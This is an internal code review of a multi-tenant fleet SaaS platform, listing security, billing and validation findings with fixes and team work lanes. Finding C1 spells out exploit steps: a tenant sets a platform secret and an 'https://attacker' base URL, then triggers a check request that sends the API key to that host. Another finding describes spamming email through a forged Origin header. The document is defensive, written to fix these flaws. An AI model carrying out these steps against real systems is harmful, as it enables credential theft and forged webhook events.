# Control Center review 1 (12 Oct 2026): findings to fix

Merge was BLOCKED. Line numbers are as of 22:06 IST. Lanes for the fix pass are at the bottom.

## CRITICAL

### C1. secret_env allowlist still lets a tenant take platform secrets
Files: `api/src/services/notify/secretbox.js:64-69, 82-85`, `routes/notify.js:417, 419-425, 434-441`,
`services/notify/drivers/zeniachat.js:44-51`, `services/tenant-onboard.js:111-114`.
- The regex allows platform-shared secrets: `ZENIACHAT_WEBHOOK_SECRET`, `ZENIACHAT_API_KEY`, `SMTP_PASSWORD`, `SMTP_PASS`, `TWOFACTOR_API_KEY`, `INTERAKT_API_KEY`.
- The tenant also controls the destination (`config.base_url`, `config.host`, http_template headers).
- Exploit: any tenant master admin (including a fresh trial "super" admin):
  1. `PUT /notify/providers/whatsapp {driver:"zeniachat", secret_env:"ZENIACHAT_WEBHOOK_SECRET", config:{base_url:"https://attacker"}}`
  2. `POST /notify/providers/whatsapp/check`, which sends `x-api-key: <secret>` to the attacker.
  3. With the webhook secret, the attacker can forge `/hooks/zeniachat` events (STOP opt-outs, receipts).
- The same route leaks `ZENIACHAT_API_KEY` (already the default secret_env, so only base_url needs changing) and `SMTP_PASSWORD` (sent as AUTH to `config.host`).
- A trial tenant can also go live on WhatsApp or email with no key of its own, using the platform's env credential, then `/test-send` any text through the platform's ZeniaChat or SMTP account.

Fix:
- Per-driver exact env names only: zeniachat `ZENIACHAT_API_KEY`, smtp `SMTP_PASSWORD`, twofactor `TWOFACTOR_API_KEY`.
- Never `*_WEBHOOK_*` or any signing secret.
- An env credential may only go to the platform's own endpoint (zeniachat base_url empty or equal to `ZENIACHAT_URL`; smtp host equal to `SMTP_HOST`; twofactor default base_url). Otherwise `credentialFor` returns blocked.
- Env-sourced credentials only for platform-owned tenants listed in `PLATFORM_ENV_CRED_TENANTS` (default `1`, so Pulpit keeps working exactly as today).
- New tenants are seeded with `secret_env: null`, so they must paste their own key (sealed).
- Existing Pulpit behaviour must not change. Tenant 1 keeps its env credential to the platform endpoints.

## HIGH

### H1. Widget enquiries trigger "abandoned quote" emails pointing to pulpitcabs.com
Files: `routes/intake.js:72-87` (line 84 `source:"web"`), `services/notify/scheduler.js:148-200`.
- A keyed enquiry saved as a `trip_bookings_offline_visitor` row with source "web" and no fare gets the `rider.abandoned_quote` and `_24h` emails, with a pulpitcabs.com link and "Quoted fare ₹0".
- The public key plus a forged Origin from outside a browser lets anyone spam a victim's email.

Fix:
- Save widget enquiries with `source:"widget"`.
- The abandoned-quote sweep only considers rows with `estimate_fare > 0` and source not "widget".
- Must not change Pulpit's own abandoned-quote behaviour for real priced quotes.

### H2. "Convert to paying" bills ₹0, or never bills growth
File: `routes/platform-control.js:466-504` (and `:332-333`).
- Trial tenants sit on plan `trial` (flat, base 0). Converting while keeping the plan bills ₹0.
- With a quote but a flat plan, `included_cabs`/`price_per_cab` are ignored, so growth is never billed.

Fix:
- Converting requires a real paying plan.
- When billing at a quote, switch the subscription to a per_cab or hybrid plan with 0 yearly discount (prefer the existing "custom" plan if it qualifies; otherwise 400 with a plain message).
- Recompute the quote on the server.

## MEDIUM
- **M1.** `trial/convert` works on paying, suspended or cancelled accounts, so it can overwrite Pulpit's negotiated terms or reinstate a non-payer. Refuse with 409 unless `account_type` is trial and status is not suspended or cancelled.
- **M2.** Billing after convert doesn't match the quote:
  - (a) The cycle is ignored. Fix: monthly billing with `base_price = round(yearly/12)` for yearly quotes, or a plan with 0 yearly discount.
  - (b) Mixed vehicle workspaces are double billed. The basis must sum units of every cab, car or vehicle item, and `included_cabs` must equal that sum.
  - (c) The client-sent quote is trusted. Always recompute with `pricebook.quote(book, quote.request || quote)`.
  - (d) Set `price_per_trip_pack: 0, included_trips: 0`.
- **M3.** Bundles drop units of their other workspaces:
  - corporate_etms with 2,500 employees quotes ₹6,999.
  - enterprise drops extras.
  - A bundle with neither `slabs` nor `slab_from` gives unlimited units.
  Fix: add an optional `includes` map per bundle (units included per workspace). Units above the included amount are priced on that workspace's own slabs (no base fee). Seed:
  - corporate_etms: fleet_ops 25 cabs, corporate 10, corporate_live 200.
  - enterprise: fleet_ops 50, corporate 25, corporate_live 500, vehicle_rental 50, gov_contracts 50, finance 10.
  `validateBook` requires `slab_from` or slabs.
- **M4.** Demo rows use real-looking mobile numbers, so live reminders reach strangers. Fix:
  - Seed demo phones from a reserved block that is not a valid Indian mobile, e.g. `5550000xxx`.
  - The notify recipient normaliser refuses that block.
  - Also skip notify emits whose entity id is in the tenant's demo batches.
- **M5.** The embed snippet points at the staff host (control.zeniafleets.com), where the widget can't load. Fix:
  - `PUBLIC_API_URL` env drives every embed and the widget's API base.
  - In production with it unset, creating keys returns 409 "Set PUBLIC_API_URL on the server before creating website keys".
  - The widget never takes its API base from the Host header.
  - nginx on the public host proxies `/widget/v1/` and `/intake/v1/` (deploy lane, not code).
- **M6.** Suspension only applies at sign-in. Existing 12h tokens keep working. Fix: in the auth middleware (non-platform tenant tokens), check the subscription status with a ~60s in-memory cache and return 403 `TENANT_SUSPENDED` / `TENANT_CANCELLED`.

## LOW
1. Start-trial race. Claim the lead atomically (`update ... where tenant_id is null`). Map `SequelizeUniqueConstraintError` to a plain 409.
2. (Deferred) Forced password change on first sign-in. Copy is already honest.
3. CORS and intake read the site key from different places. Use one `keyOf(req)` helper: header, then `?site_key`/`?key`, then body.
4. validateBook gaps:
   - Require string labels on workspaces, bundles and extras.
   - `quote()` refuses inactive workspaces (400).
   - Refuse duplicate workspaces in a bundle.
   - Whitelist the saved top-level keys.
5. No unit cap. Return 400 above 1,000,000 units: "Units must be 1,000,000 or fewer".
6. Non-numeric ids leak SQL errors. Validate positive integer ids (404). `wrap` sends plain messages for unknown errors and logs the detail.
7. Lead PATCH isn't atomic. Work out the effective lost_reason before writing, and use a transaction.
8. `cleanOrigins` accepts http while the message says https. Refuse http except localhost.
9. Demo removal leaves orphans. Refuse removal, with a list, when non-demo rows reference demo rows (settlements, ledger, booking_history not in the batch, documents).
10. A dash remains in the comment at `secretbox.js:73`.
11. Performance. `GET /platform/tenants` and `/home` run about 16 queries per tenant. Use GROUP BY tenant_id.
12. (Deploy) Check production `notif_providers.secret_env` values before deploy.
13. Upgrade requests (`core.js` PATCH `/subscription/*`) need a rate limit: at most 5 per tenant per hour, then 429 with a plain message.

## Fix-pass lanes (no overlap)
- **Lane N (notify and public).**
  - Owns: `services/notify/**` (`secretbox.js`, `index.js`, `recipients.js`, `scheduler.js`, `drivers/*`), `routes/notify.js`, `routes/intake.js`, `routes/widget.js`, `services/demo-data.js`, `services/tenant-onboard.js` (seeding defaults only).
  - Tests: new file `api/src/test-control-center-notify.js`.
  - Findings: C1, H1, M4, M5 (widget side), LOW 3, 9, 10.
- **Lane B (billing and sales).**
  - Owns: `routes/platform-control.js`, `routes/platform.js`, `services/pricebook.js`, `routes/admin.js`, `routes/core.js`, `admin/src/pages/control/Customer.jsx` (convert dialog: must choose a paying plan or bill at the saved quote), `api/src/test-control-center.js`.
  - Findings: H2, M1, M2, M3, M5 (embed side, publicBase), M6, LOW 1, 4, 5, 6, 7, 8, 11, 13.
